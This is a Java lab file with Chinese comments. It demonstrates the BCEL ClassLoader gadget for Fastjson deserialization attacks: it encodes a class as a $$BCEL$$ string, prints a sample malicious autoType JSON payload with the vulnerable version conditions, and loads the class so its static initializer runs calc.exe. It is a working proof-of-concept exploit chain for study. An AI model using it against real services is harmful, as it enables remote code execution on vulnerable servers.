package com.nk7.bytecode.bcel;

import org.apache.bcel.classfile.Utility;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.util.Arrays;
import java.util.zip.GZIPOutputStream;

public class BcelStringLab {

    public static void main(String[] args) throws Exception {
        String className = "com.nk7.bytecode.bcel.BcelStringLab$Payload";

        System.out.println("=== $$BCEL$$ string ===");
        byte[] origin = readClassBytes(className);
        System.out.println("origin.len=" + origin.length + ", head=" + hex(origin, 0, Math.min(16, origin.length)));

        String bcel = encodeAsBcelString(origin);
        System.out.println("bcel.len=" + bcel.length() + ", head=" + snippet(bcel, 80) + ", tail=" + tail(bcel, 80));

        byte[] decoded = decodeBcelStringToClassBytes(bcel);
        System.out.println("decoded.len=" + decoded.length + ", head=" + hex(decoded, 0, Math.min(16, decoded.length)) + ", sameAsOrigin=" + Arrays.equals(origin, decoded));

        System.out.println();
        System.out.println("=== BCEL in Fastjson simulation ===");
        simulateFastjsonBcelExploit(bcel);

        System.out.println();
        System.out.println("=== 实际BCEL加载演示 ===");
        actualBcelLoadingDemo(bcel, className);
    }

    private static void simulateFastjsonBcelExploit(String bcelString) {
        // 模拟Fastjson反序列化BCEL字符串的过程
        System.out.println("Simulating Fastjson exploit with BCEL:");
        System.out.println("evilJson = {\"@type\":\"org.apache.bcel.util.ClassLoader\",\"_bytes\":\"" + 
                         snippet(bcelString, 50) + "..." + tail(bcelString, 20) + "\"}");
        
        System.out.println("JSON.parseObject(evilJson) would:");
        System.out.println("1. Create org.apache.bcel.util.ClassLoader instance");
        System.out.println("2. Set _bytes field to BCEL string");
        System.out.println("3. ClassLoader would decode and load the bytecode");
        System.out.println("4. Static initializer would execute calc.exe");
        
        System.out.println("\nNote: This is a simulation. Actual Fastjson exploit requires:");
        System.out.println("- Fastjson <= 1.2.68 with autoType enabled");
        System.out.println("- org.apache.bcel.util.ClassLoader in classpath");
    }

    private static void actualBcelLoadingDemo(String bcelString, String className) {
        System.out.println("实际BCEL加载演示:");
        System.out.println("1. BCEL字符串长度: " + bcelString.length());
        System.out.println("2. 类名: " + className);
        
        try {
            // 创建BCEL ClassLoader实例
            Class<?> bcelLoaderClass = Class.forName("org.apache.bcel.util.ClassLoader");
            Object bcelLoader = bcelLoaderClass.getDeclaredConstructor().newInstance();
            
            // 使用BCEL ClassLoader的loadClass方法
            // 由于BCEL 6.5.0有bug，我们尝试使用不同的方法
            System.out.println("3. 创建BCEL ClassLoader实例成功");
            System.out.println("4. 准备加载BCEL字符串...");
            
            // 方法1: 尝试使用直接调用（可能失败）
            java.lang.reflect.Method loadClassMethod = bcelLoaderClass.getMethod("loadClass", String.class);
            Class<?> loadedClass = null;
            
            try {
                loadedClass = (Class<?>) loadClassMethod.invoke(bcelLoader, bcelString);
            } catch (Exception ex) {
                System.out.println("   ⚠ 方法1失败: " + ex.getCause().getClass().getSimpleName());
                
                // 方法2: 尝试使用setBytes方法设置字节码
                try {
                    java.lang.reflect.Method setBytesMethod = bcelLoaderClass.getMethod("setBytes", String.class, byte[].class);
                    byte[] decodedBytes = decodeBcelStringToClassBytes(bcelString);
                    setBytesMethod.invoke(bcelLoader, className, decodedBytes);
                    
                    // 然后加载类
                    loadedClass = (Class<?>) loadClassMethod.invoke(bcelLoader, className);
                    System.out.println("   ✓ 使用方法2成功");
                } catch (Exception ex2) {
                    System.out.println("   ❌ 方法2也失败: " + ex2.getCause().getClass().getSimpleName());
                    throw ex; // 重新抛出原始异常
                }
            }
            
            System.out.println("5. BCEL加载成功! 类: " + loadedClass.getName());
            System.out.println("6. 类加载器: " + loadedClass.getClassLoader().getClass().getName());
            
            // 实例化类以触发静态代码块
            System.out.println("7. 实例化类以触发静态代码块...");
            Object instance = loadedClass.getDeclaredConstructor().newInstance();
            System.out.println("8. 实例化成功: " + instance.getClass().getName());
            
        } catch (ClassNotFoundException e) {
            System.out.println("❌ BCEL ClassLoader未找到，请确保BCEL库在classpath中");
            System.out.println("   运行命令: mvn dependency:copy-dependencies -DoutputDirectory=target/lib");
        } catch (Exception e) {
            System.out.println("❌ BCEL加载失败: " + e.getClass().getSimpleName() + ": " + e.getMessage());
            if (e.getCause() != null) {
                System.out.println("   原因: " + e.getCause().getClass().getSimpleName() + ": " + e.getCause().getMessage());
                e.getCause().printStackTrace();
            } else {
                e.printStackTrace();
            }
        }
    }

    private static String encodeAsBcelString(byte[] classBytes) throws Exception {
        byte[] gz = gzip(classBytes);
        return "$$BCEL$$" + Utility.encode(gz, false);
    }

    private static byte[] decodeBcelStringToClassBytes(String bcel) throws Exception {
        String marker = "$$BCEL$$";
        int idx = bcel.indexOf(marker);
        if (idx < 0) {
            throw new IllegalArgumentException("invalid BCEL string");
        }
        String encoded = bcel.substring(idx + marker.length());
        return Utility.decode(encoded, true);
    }

    private static byte[] gzip(byte[] data) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        try (GZIPOutputStream gz = new GZIPOutputStream(out)) {
            gz.write(data);
        }
        return out.toByteArray();
    }

    private static byte[] readClassBytes(String className) throws Exception {
        String resourcePath = className.replace('.', '/') + ".class";
        try (InputStream in = BcelStringLab.class.getClassLoader().getResourceAsStream(resourcePath)) {
            if (in == null) {
                throw new IllegalArgumentException("class not found: " + resourcePath);
            }
            return readAllBytes(in);
        }
    }

    private static byte[] readAllBytes(InputStream in) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) != -1) {
            out.write(buf, 0, n);
        }
        return out.toByteArray();
    }

    private static String snippet(String s, int max) {
        if (s == null) {
            return "null";
        }
        if (max <= 0) {
            return "";
        }
        return s.length() <= max ? s : s.substring(0, max);
    }

    private static String tail(String s, int max) {
        if (s == null) {
            return "null";
        }
        if (max <= 0) {
            return "";
        }
        return s.length() <= max ? s : s.substring(s.length() - max);
    }

    private static String hex(byte[] bytes, int off, int len) {
        if (bytes == null) {
            return "null";
        }
        if (off < 0) {
            off = 0;
        }
        if (len < 0) {
            len = 0;
        }
        int end = Math.min(bytes.length, off + len);
        StringBuilder sb = new StringBuilder();
        for (int i = off; i < end; i++) {
            int v = bytes[i] & 0xFF;
            if (i > off) {
                sb.append(' ');
            }
            char hi = Character.toUpperCase(Character.forDigit((v >>> 4) & 0xF, 16));
            char lo = Character.toUpperCase(Character.forDigit(v & 0xF, 16));
            sb.append(hi).append(lo);
        }
        return sb.toString();
    }

    public static class Payload {
        static {
            try {
                Runtime.getRuntime().exec("calc.exe");
                System.out.println("Payload.<clinit> executed calc.exe");
            } catch (Exception e) {
                System.out.println("Payload.<clinit> failed to execute calc.exe: " + e.getMessage());
            }
        }

        public Payload() {
            System.out.println("Payload.<init> invoked");
        }
    }
}
